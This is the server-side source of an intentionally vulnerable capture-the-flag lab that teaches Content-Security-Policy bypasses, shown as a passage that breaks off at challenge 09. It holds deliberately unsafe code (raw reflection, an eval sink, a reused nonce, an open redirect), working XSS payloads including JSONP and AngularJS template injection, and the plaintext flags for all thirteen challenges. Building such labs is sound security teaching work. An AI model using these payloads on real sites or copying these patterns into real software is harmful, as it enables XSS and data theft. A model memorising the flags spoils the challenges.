// Cloudflare Pages advanced-mode worker for the CSP Bypass Lab (app origin).
// Intentionally vulnerable teaching lab. Do not copy these patterns into real apps.

const STATIC_NONCE = 'hardcoded-nonce-2026';
const PIN = '4821';
const GIF = Uint8Array.from(atob('R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw=='), (c) => c.charCodeAt(0));
const JSONP_CALLBACK_RE = /^[A-Za-z_$][A-Za-z0-9_$.]*$/;
const STATE_CACHE_URL = 'https://csp-bypass-lab-state.example.com/state';

const CHALLENGES = [
  { id: '01', title: 'Report-Only is not enforced', diff: 'Easy',
    summary: 'A strict-looking policy is sent as Content-Security-Policy-Report-Only. Nothing is blocked.' },
  { id: '02', title: 'unsafe-inline', diff: 'Easy',
    summary: "script-src allows 'unsafe-inline'. Classic inline XSS just runs." },
  { id: '03', title: 'Meta CSP applied too late', diff: 'Easy',
    summary: 'The CSP is delivered in a <meta> tag placed after your injected input in <head>.' },
  { id: '04', title: 'unsafe-eval', diff: 'Easy',
    summary: "Inline scripts are blocked, but the app evaluates your input with eval() and the policy allows 'unsafe-eval'." },
  { id: '05', title: 'data: URI scripts', diff: 'Easy',
    summary: 'script-src includes data:, so a <script> can load its code from a data: URL.' },
  { id: '06', title: 'JSONP on an allowlisted CDN', diff: 'Medium',
    summary: 'script-src trusts a third-party CDN that hosts a JSONP endpoint with no callback restriction.' },
  { id: '07', title: 'AngularJS CSTI from the allowlisted CDN', diff: 'Medium',
    summary: 'The allowlisted CDN hosts AngularJS 1.6.9. Load it and inject an Angular expression template.' },
  { id: '08', title: 'Path allowlist + open redirect', diff: 'Hard',
    summary: 'Only /trusted/ scripts are allowed on this origin. /trusted/go is an open redirect to a same-origin JSONP endpoint.' },
  { id: '09', title: "'self' + same-origin JSONP", diff: 'Easy',
    summary: "script-src 'self' allows any same-origin URL that returns JavaScript — here a JSONP API." },
  { id: '10', title: "base-uri missing: hijack a nonce'd relative script", diff: 'Hard',
    summary: "Per-response nonce + strict-dynamic, but no base-uri. The page has a relative nonce'd script after your injection point." },
  { id: '11', title: 'Hardcoded / reused nonce', diff: 'Medium',
    summary: 'The nonce is identical in every response, so anyone can attach it to an inline script.' },
  { id: '12', title: 'strict-dynamic gadget', diff: 'Hard',
    summary: 'No host allowlist at all — only a nonce + strict-dynamic. A trusted loader turns ?widget= into a <script>.' },
  { id: '13', title: 'Blind CSS exfiltration', diff: 'Hard',
    summary: 'No JavaScript needed. Inject CSS that asks yes/no questions about a secret attribute and leaks it via CDN requests.' },
];

// One humorous leetspeak flag per challenge. Flags live ONLY on the server: never sent
// on page load, never stored in a cookie. A JS exploit must prove in-page execution to
// /api/prove with a per-session canary before the server releases the flag to that
// payload. Correct flags are verified by /api/check.
const PROVE_CIDS = new Set(Object.keys({
  '01': 1, '02': 1, '03': 1, '04': 1, '05': 1, '07': 1, '10': 1, '11': 1, '12': 1,
}));
const FLAGS = {
  '01': '401EG{r3p0r7_0nly_15_ju57_4_rum0r}',
  '02': '401EG{1nl1n3_15_f1n3_wh47_c0uld_g0_wr0ng}',
  '03': '401EG{m37a_c5p_4lw4y5_4rr1v35_l47e}',
  '04': '401EG{3v4l_15_ju57_c0d3_w17h_7ru57_155u35}',
  '05': '401EG{d474_ur1_1_h4rdly_kn3w_ur1}',
  '06': '401EG{7ru57_7h3_cdn_17_w1ll_c4ll_y0u_b4ck}',
  '07': '401EG{4ngul4r_1_6_9_5_15_4_54ndb0x_w17h0u7_7h3_54nd}',
  '08': '401EG{p47h5_4r3_5ugg3571v3_4f73r_4_r3d1r3c7}',
  '09': '401EG{5elf_15_j50np_w17h_b3n3f175}',
  '10': '401EG{7h3_n0nc3_15_v4l1d_7h3_l0c4710n_15_n07}',
  '11': '401EG{4_n0nc3_7h47_n3v3r_ch4ng35_15_ju57_4_p455w0rd}',
  '12': '401EG{7ru57_m3_7ru57_y0u_7ru57_7h3_g4dg37}',
  '13': '401EG{y0ur_p1n_15_5p34k1ng_1n_53l3c70r5}',
};

// ---------------------------------------------------------------------------
// State (per-app-origin). Memory first; Cache API is used as best-effort persistence.
// ---------------------------------------------------------------------------

let state = null;
let stateLoading = null;

async function getState() {
  if (state) return state;
  if (!stateLoading) {
    stateLoading = (async () => {
      let loaded = null;
      try {
        const cache = caches.default;
        const hit = await cache.match(new Request(STATE_CACHE_URL));
        if (hit) loaded = await hit.json();
      } catch (e) {}
      state = loaded && typeof loaded === 'object'
        ? { solved: loaded.solved && typeof loaded.solved === 'object' ? loaded.solved : {},
            leaks: Array.isArray(loaded.leaks) ? loaded.leaks : [],
            canaries: loaded.canaries && typeof loaded.canaries === 'object' ? loaded.canaries : {},
            proven: loaded.proven && typeof loaded.proven === 'object' ? loaded.proven : {} }
        : { solved: {}, leaks: [], canaries: {}, proven: {} };
      return state;
    })();
  }
  return stateLoading;
}

async function persistState() {
  if (!state) return;
  try {
    const cache = caches.default;
    await cache.put(
      new Request(STATE_CACHE_URL),
      new Response(JSON.stringify(state), {
        headers: { 'Content-Type': 'application/json', 'Cache-Control': 'public, max-age=31536000' },
      })
    );
  } catch (e) {}
}

async function isSolved(cid) {
  const s = await getState();
  return !!s.solved[cid];
}

async function markSolved(cid) {
  const s = await getState();
  if (!s.solved[cid]) {
    s.solved[cid] = true;
    await persistState();
  }
}

function cookieValue(header, name) {
  for (const part of String(header || '').split(';')) {
    const seg = part.trim();
    if (seg.startsWith(name + '=')) return seg.slice(name.length + 1);
  }
  return '';
}

function sidFromRequest(request) {
  const sid = cookieValue(request.headers.get('Cookie'), 'lab_sid');
  return /^[0-9a-f]{32}$/.test(sid) ? sid : '';
}

async function canaryFor(sid, cid) {
  const s = await getState();
  const key = sid + ':' + cid;
  if (!s.canaries[key]) {
    const arr = new Uint8Array(16);
    crypto.getRandomValues(arr);
    s.canaries[key] = Array.from(arr, (b) => b.toString(16).padStart(2, '0')).join('');
    await persistState();
  }
  return s.canaries[key];
}

async function addLeak(entry) {
  const s = await getState();
  s.leaks.push(entry);
  if (s.leaks.length > 200) s.leaks = s.leaks.slice(-200);
  await persistState();
}

async function resetState() {
  state = { solved: {}, leaks: [], canaries: {}, proven: {} };
  stateLoading = Promise.resolve(state);
  await persistState();
}

// ---------------------------------------------------------------------------
// HTML helpers
// ---------------------------------------------------------------------------

function esc(s) {
  return String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#x27;' }[c]));
}

function first(params, key, def = '') {
  const vals = params.getAll(key);
  return vals.length ? vals[0] : def;
}

function codeBlock(text) {
  return '<pre class="code">' + esc(text) + '</pre>';
}

function ol(items) {
  return '<ol>' + items.map((x) => '<li>' + x + '</li>').join('') + '</ol>';
}

function ul(items) {
  return '<ul>' + items.map((x) => '<li>' + x + '</li>').join('') + '</ul>';
}

function targetForm(param, value = '', label = 'Query', placeholder = 'Enter a value or payload…', action = '') {
  return (
    '<form class="lab-form" method="get" action="' + esc(action) + '">' +
    '<label for="lab-input">' + esc(label) + '</label>' +
    '<div class="row">' +
    '<input id="lab-input" type="text" name="' + esc(param) + '" value="' + esc(value) + '" ' +
    'placeholder="' + esc(placeholder) + '" autocomplete="off" spellcheck="false">' +
    '<button type="submit">Run</button>' +
    '</div></form>'
  );
}

function outputBox(cid, inner, suffix = '') {
  return (
    '<div class="browser">' +
    '<div class="browser-url">/ch/' + esc(cid) + '/' + esc(suffix) + '</div>' +
    '<div class="target-out">' + inner + '</div>' +
    '</div>'
  );
}

function echoTarget(q, extraAfter = '', cid = '', suffix = '?q=…') {
  const inner = q ? q : '<span class="muted">(waiting for input — open Show Inst to get the payload)</span>';
  return (
    targetForm('q', q, 'Query (reflected raw into the page)') +
    outputBox(cid, '<span class="out-label">Result</span> ' + inner, suffix) +
    extraAfter
  );
}

function qLink(cid, param, value, prefix = '') {
  return prefix + '/ch/' + cid + '/?' + param + '=' + encodeURIComponent(String(value));
}

function proveJs(cid) {
  return (
    "(async()=>{for(let i=0;i<50;i++){const t=document.documentElement.dataset.labCanary;" +
    "if(t)break;await new Promise(r=>setTimeout(r,100))}" +
    "const t=document.documentElement.dataset.labCanary;" +
    "const r=await fetch('/api/prove',{method:'POST',headers:{'Content-Type':'application/json'}," +
    "body:JSON.stringify({c:'" + String(cid) + "',t})});" +
    "const d=await r.json();alert(d.flag||'prove failed')})()"
  );
}

function inst(opts) {
  const whyHtml = '<p class="why">' + opts.why + '</p>';
  const parts = [whyHtml];
  if (opts.steps) parts.push(ol(opts.steps));
  if (opts.payload !== undefined && opts.payload !== null) {
    let head = '<div class="payload-head"><span>' + esc(opts.payloadLabel || 'Payload') + '</span>';
    if (opts.tryUrl) {
      head += '<a class="btn try" href="' + esc(opts.tryUrl) + '">' + esc(opts.tryLabel || 'Run this payload') + '</a>';
    }
    head += '</div>';
    parts.push(head + codeBlock(opts.payload));
  }
  if (opts.note) parts.push('<div class="note">' + opts.note + '</div>');
  if (opts.extra) parts.push(opts.extra);
  return { why: whyHtml, full: parts.join('') };
}

function lockedInstHint(cid) {
  let body;
  if (cid === '06' || cid === '08' || cid === '09') {
    body = 'This challenge blocks inline scripts, but its JSONP endpoint runs attacker-chosen ' +
      'callback code in this page. Load the allowed JSONP endpoint from this challenge with ' +
      'a callback such as <code>alert</code> — the endpoint hands the flag to that callback ' +
      'only for requests coming from this challenge page (no flag cookie is ever set).';
  } else if (cid === '13') {
    body = 'No JavaScript is needed. Leak the secret PIN one digit at a time with CSS attribute ' +
      'selectors and CDN requests. When the full 4-digit PIN reaches the leak log, your ' +
      'session is marked as proven server-side and the flag is revealed on the ' +
      '<a href="/leaks">leak log</a>.';
  } else {
    body = 'To capture the flag, get JavaScript execution in this challenge and prove it to ' +
      '<code>/api/prove</code> with this session\'s canary ' +
      '(<code>document.documentElement.dataset.labCanary</code>, fetched by the lab UI on ' +
      'page load). A correct proof releases the flag to your payload — there is no flag ' +
      'cookie to copy:' + codeBlock(proveJs(cid));
  }
  return '<div class="locked-note"><strong>🔒 Solution locked.</strong> Submit the correct flag to unlock the full ' +
    'step-by-step payload.</div><p class="hint">' + body + '</p>';
}

function flagCardHint(cid) {
  if (cid === '13') {
    return "Leak the full 4-digit PIN to the CDN <code>/leak</code> endpoint. The full leak marks " +
      "your session proven server-side and reveals the flag on the " +
      '<a href="/leaks">leak log</a> — open it in this browser, read the flag there, then ' +
      'paste it below to verify it and mark the challenge solved. No flag cookie is ever set.';
  }
  if (cid === '06' || cid === '08' || cid === '09') {
    return 'Once your JSONP payload executes on this page, the callback is handed the flag ' +
      'directly (no flag cookie is ever set). Read it from the alert/output, then paste it ' +
      'below to verify it and mark the challenge solved.';
  }
  return 'The flag lives only on the server — there is nothing to copy from cookies or page source. ' +
    'Once your exploit runs JavaScript in this page, have it call <code>/api/prove</code> ' +
    '(<code>POST</code> JSON <code>&#123;"c":"' + esc(cid) + '","t":canary&#125;</code>) with this ' +
    "session's canary (<code>document.documentElement.dataset.labCanary</code>). A correct proof " +
    'releases the flag to your payload; then paste it below to verify and mark solved.';
}

async function shell(o) {
  const solved = await isSolved(o.cid);
  const bannerHidden = solved ? '' : ' hidden';
  const pillCls = solved ? 'pill solved' : 'pill';
  const pillText = solved ? 'SOLVED ✅' : 'Not solved';
  let instBody = o.instHtml;
  let instSummary = 'Show Inst';
  let instCls = 'inst card';
  if (o.instHtml && typeof o.instHtml === 'object') {
    if (solved) {
      instBody = o.instHtml.full;
    } else {
      instBody = o.instHtml.why + lockedInstHint(o.cid);
      instSummary = 'Show Inst (locked 🔒)';
      instCls = 'inst card locked';
    }
  }
  const bannerText = solved
    ? '✅ Solved — nice work! Show Inst contains the full explanation and payload.'
    : '✅ Solved — nice work! Reload to unlock the full Show Inst.';
  const flagHint = flagCardHint(o.cid);
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>401 EG Labs ${esc(o.cid)} — ${esc(o.title)}</title>
<link rel="stylesheet" href="/static/lab.css">
${o.extraHead || ''}
${o.metaCsp || ''}
${o.headScripts || ''}
</head>
<body>
<header class="topbar">
  <a class="brand" href="${esc(o.linkPrefix || '')}/">401 EG | Labs</a>
  <div class="meta">
    <span class="badge diff-${esc(o.diff.toLowerCase())}">${esc(o.diff)}</span>
    <span id="solved-pill" class="${pillCls}">${pillText}</span>
  </div>
</header>
<main class="wrap">
  <section class="card brief">
    <div class="crumbs"><a href="${esc(o.linkPrefix || '')}/">← Dashboard</a> <span>/</span> Challenge ${esc(o.cid)}</div>
    <h1>${esc(o.title)}</h1>
    <p class="lede">${esc(o.summary)}</p>
    <p class="learn"><strong>Learn:</strong> ${esc(o.learn)}</p>
    <div class="policy">
      <span>${esc(o.policyLabel || 'Policy enforced on this page')}</span>
      <pre>${esc(o.policyDisplay)}</pre>
    </div>
    <div id="solved-banner" class="solved-banner"${bannerHidden}>${bannerText}</div>
  </section>
  <details class="${instCls}">
    <summary>${instSummary}</summary>
    <div class="inst-body">${instBody}</div>
  </details>
  <section class="app card">
    <div class="app-bar"><span class="dot"></span><span>Target app</span><span class="url">/ch/${esc(o.cid)}/</span></div>
    <div class="app-body">${o.targetHtml}</div>
  </section>
  <section class="card flag-card" id="flag-card">
    <h2>🚩 Capture the flag</h2>
    <p class="hint">${flagHint}</p>
    <form id="flag-form" class="lab-form flag-form" data-cid="${esc(o.cid)}">
      <label for="flag-input">Challenge ${esc(o.cid)} flag (format <code>401EG&#123;...&#125;</code>)</label>
      <div class="row">
        <input id="flag-input" type="text" name="flag" placeholder="401EG&#123;...&#125;" autocomplete="off" spellcheck="false" autocapitalize="off">
        <button type="submit">Check flag</button>
      </div>
    </form>
    <p id="flag-result" class="flag-result" role="status" aria-live="polite"></p>
  </section>
</main>
</body>
</html>`;
}

function headerPolicy(policy) {
  return 'Content-Security-Policy: ' + policy;
}

function randomHex(bytes = 16) {
  const arr = new Uint8Array(bytes);
  crypto.getRandomValues(arr);
  return Array.from(arr, (b) => b.toString(16).padStart(2, '0')).join('');
}

// ---------------------------------------------------------------------------
// Origin helpers
// ---------------------------------------------------------------------------

function cdnOrigin(url, env) {
  const fromEnv = env && env.CDN_ORIGIN;
  if (fromEnv) return String(fromEnv).replace(/\/+$/, '');
  const host = url.hostname;
  if (host === 'localhost' || host === '127.0.0.1') {
    return url.protocol + '//' + host + ':8789';
  }
  // Production: the fake CDN is served on its own custom domain (see wrangler.cdn.toml).
  return 'https://cdn.csp.egyptorigin.com';
}

// ---------------------------------------------------------------------------
// Challenge builders
// ---------------------------------------------------------------------------

async function build_01(params, url, env) {
  const q = first(params, 'q');
  const policy = "default-src 'self'; script-src 'none'; img-src 'self'; connect-src 'self'";
  const payload = '<script>' + proveJs('01') + '</script>';
  const instHtml = inst({
    why: 'The policy is sent as <code>Content-Security-Policy-<b>Report-Only</b></code>. Browsers only ' +
      '<i>report</i> violations to the console/report-uri — they <b>never block anything</b>. Teams enable ' +
      'Report-Only while testing a policy and sometimes ship it to production by mistake.',
    steps: [
      'Look at the policy line: the header name ends with <code>-Report-Only</code>.',
      'Fire any ordinary inline XSS payload that claims the flag with <code>/api/prove</code>. It executes normally, even though the console shows a CSP violation report.',
    ],
    payload,
    tryUrl: qLink('01', 'q', payload),
    note: 'Open DevTools → Console after clicking: you will see a violation <i>report</i> for the inline script, ' +
      'but the flag alert already fired. Report-Only is telemetry, not enforcement.',
  });
  const target = echoTarget(q, '', '01');
  const body = await shell({
    cid: '01', title: 'Report-Only is not enforced', diff: 'Easy',
    summary: 'The search page reflects your input raw into HTML. The CSP header looks strict — but it only reports.',
    learn: 'Content-Security-Policy-Report-Only never blocks anything.',
    policyDisplay: headerPolicy(policy) + '   ← note: Report-Only',
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=01"></script>',
  });
  return { headers: { 'Content-Security-Policy-Report-Only': policy }, body };
}

async function build_02(params, url, env) {
  const q = first(params, 'q');
  const policy = "default-src 'self'; script-src 'self' 'unsafe-inline'; img-src 'self'; connect-src 'self'";
  const payload = '<script>' + proveJs('02') + '</script>';
  const instHtml = inst({
    why: "<code>script-src</code> contains <code>'unsafe-inline'</code> and there is <b>no nonce, hash or " +
      "<code>'strict-dynamic'</code></b> in the policy. Inline scripts and inline event handlers are allowed.",
    steps: [
      "Confirm the policy says <code>'unsafe-inline'</code> and has no nonce/hash/strict-dynamic.",
      'Inject a plain inline script that calls <code>/api/prove</code> (or an inline event handler such as ' +
        '<code>&lt;img src=x onerror="…"&gt;</code>).',
    ],
    payload,
    tryUrl: qLink('02', 'q', payload),
    note: "CTF trap: if the policy also contained a <code>'nonce-…'</code>, a hash, or <code>'strict-dynamic'</code>, " +
      "browsers would <b>silently ignore</b> <code>'unsafe-inline'</code>. Always check for a nonce first. " +
      'Other inline vectors: <code>&lt;img src=x onerror="…"&gt;</code>, <code>&lt;svg onload=…&gt;</code>.',
  });
  const target = echoTarget(q, '', '02');
  const body = await shell({
    cid: '02', title: 'unsafe-inline', diff: 'Easy',
    summary: 'The search page reflects your input raw into HTML, and the policy permits inline script.',
    learn: "'unsafe-inline' allows classic inline XSS — unless a nonce/hash/strict-dynamic overrides it.",
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=02"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_03(params, url, env) {
  const name = first(params, 'name');
  const policy = "default-src 'self'; script-src 'self'; img-src 'self'; connect-src 'self'";
  const payload = '"><script>' + proveJs('03') + '</script>';
  const instHtml = inst({
    why: 'A CSP delivered in <code>&lt;meta http-equiv="Content-Security-Policy"&gt;</code> only applies to ' +
      'content the browser parses <b>after</b> that meta tag. This app prints your name into ' +
      '<code>&lt;meta name="description" content="Welcome, …"&gt;</code> in <code>&lt;head&gt;</code>, ' +
      '<b>before</b> its own CSP meta tag.',
    steps: [
      'Because the reflection happens inside an HTML attribute before the CSP meta, break out of the attribute: ' +
        'send <code>"&gt;</code> followed by a script.',
      'The injected script is parsed and executes before the browser reaches the CSP meta tag below it, so the policy ' +
        'never had a chance to apply.',
    ],
    payload,
    tryUrl: qLink('03', 'name', payload),
    note: 'Meta-delivered CSP also cannot use <code>frame-ancestors</code>, <code>sandbox</code> or ' +
      '<code>report-uri</code>, and multiple headers/policies intersect. Best practice: send CSP as an HTTP ' +
      'response header. Here even a “strict” <code>script-src \'self\'</code> was bypassed purely by tag ordering.',
  });
  const target = (
    targetForm('name', name, 'Display name — reflected inside <meta name="description"> in <head>, before the CSP <meta>') +
    outputBox(
      '03',
      '<span class="out-label">Head metadata written by the app</span> ' +
        (name ? '&lt;meta name="description" content="Welcome, ' + esc(name) + '"&gt;'
              : '<span class="muted">(no name yet)</span>'),
      '?name=…'
    )
  );
  const extraHead = '<script src="/static/lab.js?c=03"></script>\n<meta name="description" content="Welcome, ' + name + '">';
  const metaCsp = '<meta http-equiv="Content-Security-Policy" content="' + esc(policy) + '">';
  const body = await shell({
    cid: '03', title: 'Meta CSP applied too late', diff: 'Easy',
    summary: 'The target app reflects your name into a <meta> description in <head> and then sets CSP with a <meta> tag right after it.',
    learn: 'A <meta> CSP only covers content parsed after it; inject before the tag and you are outside the policy.',
    policyDisplay: '<meta http-equiv="Content-Security-Policy" content="' + policy + '">',
    policyLabel: 'Policy delivered via <meta> (no HTTP header)',
    instHtml, targetHtml: target,
    extraHead, metaCsp, headScripts: '',
  });
  return { headers: {}, body };
}

async function build_04(params, url, env) {
  const code = first(params, 'code');
  const policy = "default-src 'self'; script-src 'self' 'unsafe-eval'; img-src 'self'; connect-src 'self'";
  const payload = proveJs('04') + ';';
  const instHtml = inst({
    why: "Inline <code>&lt;script&gt;</code> tags are blocked (no <code>'unsafe-inline'</code>), but " +
      "<code>script-src</code> allows <code>'unsafe-eval'</code>. This app has a debug calculator that passes the " +
      '<code>?code=</code> parameter straight to <code>eval()</code>.',
    steps: [
      'The vulnerability is the eval sink, not HTML injection: the app itself evaluates your string.',
      "With <code>'unsafe-eval'</code> in the policy, <code>eval()</code>, <code>new Function()</code> and string " +
        'arguments to <code>setTimeout</code>/<code>setInterval</code> are all allowed to run attacker JavaScript.',
    ],
    payload,
    tryUrl: qLink('04', 'code', payload),
    note: "Alternatives that also work here: <code>Function(\"…\")()</code>, <code>setTimeout(\"…\", 0)</code>, " +
      "<code>eval(atob('…'))</code>. On a page without <code>'unsafe-eval'</code>, those calls throw a CSP error. " +
      'Also note: this challenge has no HTML injection at all — CSP only restricts execution, it does not fix ' +
      'dangerous sinks like eval.',
  });
  const target = (
    '<p class="hint">Insecure debug calculator: reads <code>?code=</code> on load and runs it through ' +
    '<code>eval()</code>.</p>' +
    targetForm('code', code, 'Expression to evaluate', 'e.g. 2 + 2') +
    outputBox('04', '<span class="out-label">eval() result</span> <span id="calc-out">' +
      (code ? esc(code) : '—') + '</span>', '?code=…') +
    '<script src="/ch/04/app.js"></script>'
  );
  const body = await shell({
    cid: '04', title: 'unsafe-eval', diff: 'Easy',
    summary: "Inline scripts are blocked, but the app evals your input and the policy allows 'unsafe-eval'.",
    learn: "'unsafe-eval' turns eval()/Function()/setTimeout(string) into a direct JS execution primitive.",
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=04"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_05(params, url, env) {
  const q = first(params, 'q');
  const policy = "default-src 'self'; script-src 'self' data:; img-src 'self'; connect-src 'self'";
  const payload = '<script src="data:text/javascript,' + proveJs('05') + '"></script>';
  const instHtml = inst({
    why: "<code>script-src</code> includes the scheme <code>data:</code>. That means a script element may load its " +
      "entire code from a <code>data:</code> URL, which is attacker-controlled.",
    steps: [
      'Inject a script tag whose <code>src</code> is a <code>data:text/javascript,...</code> URL containing your code.',
      "The browser checks the script's source against the policy, sees <code>data:</code> is allowed, and executes it.",
    ],
    payload,
    tryUrl: qLink('05', 'q', payload),
    note: 'Lots of policies accidentally allow <code>data:</code> for images or fonts and then also add it to ' +
      '<code>script-src</code> (or use a wildcard <code>*</code> / <code>https:</code>). ' +
      'The code can be URL-encoded if needed: <code>data:text/javascript,alert(1)</code> or base64 with ' +
      '<code>;base64,</code>.',
  });
  const target = echoTarget(q, '', '05');
  const body = await shell({
    cid: '05', title: 'data: URI scripts', diff: 'Easy',
    summary: 'The search page reflects your input raw into HTML and script-src includes data:.',
    learn: 'data: in script-src lets you load attacker JS from a data: URL.',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=05"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_06(params, url, env) {
  const q = first(params, 'q');
  const CDN = cdnOrigin(url, env);
  const policy = "default-src 'self'; script-src 'self' " + CDN + "; img-src 'self'; connect-src 'self'";
  const payload = '<script src="' + CDN + '/jsonp?callback=alert"></script>';
  const instHtml = inst({
    why: 'The host allowlist includes the third-party CDN <code>' + esc(CDN) + '</code>. That CDN exposes a ' +
      'JSONP endpoint (<code>/jsonp?callback=NAME</code>) that wraps its JSON in an arbitrary JavaScript ' +
      'callback name. JSONP is executable JavaScript served from an origin the policy trusts.',
    steps: [
      'Inspect the allowlisted origins: any third-party origin is part of your attack surface (JSONP, libraries, ' +
        'analytics, user content).',
      'Load the allowlisted origin directly (the lab CDN lists its endpoints) and find <code>/jsonp?callback=</code>.',
      'Inject a script tag pointing at the JSONP URL. The browser sees a script from an allowed host and runs it; ' +
        'the response calls your callback with the flag when requested from this challenge page.',
    ],
    payload,
    tryUrl: qLink('06', 'q', payload),
    note: 'Real-world versions: Google/Facebook/analytics JSONP endpoints, callback parameters on allowlisted ' +
      'domains, or JSONP on <code>*.googleapis.com</code>. Try <code>?callback=alert</code> to see the raw JSON ' +
      'passed to alert. A JSONP endpoint that reflects the callback with minimal validation is a full XSS ' +
      'primitive on every site that allowlists it — host allowlists are only as strong as the weakest script ' +
      'hosted on those origins.',
  });
  const target = echoTarget(q, '', '06');
  const body = await shell({
    cid: '06', title: 'JSONP on an allowlisted CDN', diff: 'Medium',
    summary: 'script-src trusts the third-party CDN at ' + CDN + ', which hosts a JSONP endpoint.',
    learn: 'Allowlisted hosts can serve attacker-executable JS (JSONP, user uploads, insecure libraries).',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=06"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_07(params, url, env) {
  const q = first(params, 'q');
  const CDN = cdnOrigin(url, env);
  const policy = "script-src 'self' " + CDN + " 'unsafe-eval'; img-src 'self'; connect-src 'self'";
  const payload = '<script src="' + CDN + '/angular.min.js"></script>\n' +
    '<div ng-app>{{constructor.constructor("' + proveJs('07') + '")()}}</div>';
  const instHtml = inst({
    why: 'The allowlist trusts the CDN at <code>' + esc(CDN) + '</code>, and that CDN hosts <b>AngularJS 1.6.9</b> ' +
      '(<code>/angular.min.js</code>). Any HTML you inject is compiled by Angular if it lands in an ' +
      '<code>ng-app</code> subtree, so Angular expressions in <code>{{ }}</code> become a script injection ' +
      'primitive (client-side template injection). AngularJS 1.6 removed its expression sandbox, and the policy ' +
      "here also has <code>'unsafe-eval'</code>, so the classic <code>constructor.constructor</code> escape " +
      'reaches the <code>Function</code> constructor and runs arbitrary JS.',
    steps: [
      'Notice the app does not load Angular itself — but the CDN hosts it and the security policy trusts the CDN.',
      'Inject a script tag loading Angular from the CDN, plus an <code>ng-app</code> element containing an Angular ' +
        'expression. Both are part of the initial HTML parse, so Angular bootstraps on DOMContentLoaded.',
      'The expression <code>{{constructor.constructor("…")()}}</code> evaluates in the Angular scope: ' +
        '<code>constructor</code> resolves to Object, its <code>constructor</code> is Function, and calling it with ' +
        'a string executes that JavaScript — here the string calls <code>/api/prove</code>.',
    ],
    payload,
    tryUrl: qLink('07', 'q', payload),
    note: 'Key idea: allowing a broad CDN allowlist often means allowing every JS framework hosted there. If the ' +
      'app already includes Angular, you only need the <code>{{…}}</code> payload. Without <code>\'unsafe-eval\'</code>, ' +
      'the <code>Function</code> constructor is blocked by CSP, so Angular CSTI would need a different escape or a ' +
      'non-Function gadget. The takeaway: library gadgets on allowlisted origins are CSP bypasses.',
  });
  const target = echoTarget(q, '', '07');
  const body = await shell({
    cid: '07', title: 'AngularJS CSTI from the allowlisted CDN', diff: 'Medium',
    summary: 'The allowlisted CDN hosts AngularJS 1.6.9. Load it and inject an Angular expression inside ng-app.',
    learn: 'Allowlisted CDNs host frameworks you can turn into JS execution (Angular CSTI, gadgets).',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/static/lab.js?c=07"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_08(params, url, env) {
  const q = first(params, 'q');
  const APP = url.origin;
  const policy = 'default-src \'self\'; script-src ' + APP + '/trusted/; img-src \'self\'; connect-src \'self\'';
  const payload = '<script src="/trusted/go?to=/api/jsonp?callback=alert"></script>';
  const blocked = '<script src="/api/jsonp?callback=alert"></script>';
  const instHtml = inst({
    why: '<code>script-src</code> only allows script URLs whose path starts with <code>/trusted/</code> on this origin ' +
      '(a path-based allowlist). The same origin also has a JSONP endpoint at <code>/api/jsonp</code>, but that ' +
      'path is not under <code>/trusted/</code>, so loading it directly is blocked. Inside the allowed path sits ' +
      'an <b>open redirect</b>: <code>/trusted/go?to=…</code> returns a 302 to any URL you give it. Per the CSP ' +
      'spec, <b>path matching is skipped once a URL has been redirected</b> — only scheme, host and port are ' +
      're-checked. So an allowed URL that redirects to another path on the same origin is still treated as allowed.',
    steps: [
      'Try the obvious same-origin JSONP payload directly — the browser blocks it because <code>/api/jsonp</code> is ' +
        'not under the allowed path <code>/trusted/</code>.',
      'Find something under the allowed path that the server can be told to redirect to a different path: the open ' +
        'redirect <code>/trusted/go?to=/api/jsonp?callback=alert</code>.',
      'Inject a script whose src is the allowed redirect URL. The initial request matches the path allowlist; after ' +
        'the 302 to <code>/api/jsonp?callback=alert</code>, the redirect target is same-origin so it passes and the JSONP ' +
        'response executes with the flag.',
    ],
    payload,
    tryUrl: qLink('08', 'q', payload),
    extra: '<div class="payload-head"><span>What fails (direct load, wrong path)</span></div>' + codeBlock(blocked),
    note: 'Why path allowlists are fragile: redirects skip path checks, and subtle URL normalisation bugs have ' +
      'historically existed. Also note the open redirect itself is a separate bug that becomes critical once ' +
      'chained with CSP. Prefer nonces/hashes over path allowlists; if you must use paths, make sure no open ' +
      'redirects or user-controlled files live under them.',
  });
  const target = echoTarget(q, '', '08');
  const body = await shell({
    cid: '08', title: 'Path allowlist + open redirect', diff: 'Hard',
    summary: 'script-src allows only /trusted/ scripts on this origin, but /trusted/go is an open redirect to a same-origin JSONP endpoint.',
    learn: 'CSP path allowlists can be bypassed via redirects: the path component is ignored after a redirect.',
    policyDisplay: headerPolicy(policy),
    instHtml, targetHtml: target,
    headScripts: '<script src="/trusted/lab.js?c=08"></script>',
  });
  return { headers: { 'Content-Security-Policy': policy }, body };
}

async function build_09(params, url, env) {
  const q = first(params, 'q');
  const policy = "default-src 'self'; script-src 'self'; img-src 'self'; connect-src 'self'";
  const payload = '<script src="/api/jsonp?callback=alert"></script>';
  const instHtml = inst({
    why: "<code>script-src 'self'</code> allows any script URL on the same origin. That is much broader than “my " +
      'static bundle”: it includes every same-origin endpoint that can be made to return JavaScript. This app ' +
      'exposes a same-origin JSONP endpoint at <code>/api/jsonp?callback=</code>.',
    steps: [
      '‘self’ means the whole origin, including APIs, uploads and dynamic routes.',
      'Find a same-origin endpoint that returns attacker-influenced JavaScript — here the JSONP callback is ' +
        'reflected into the response.',
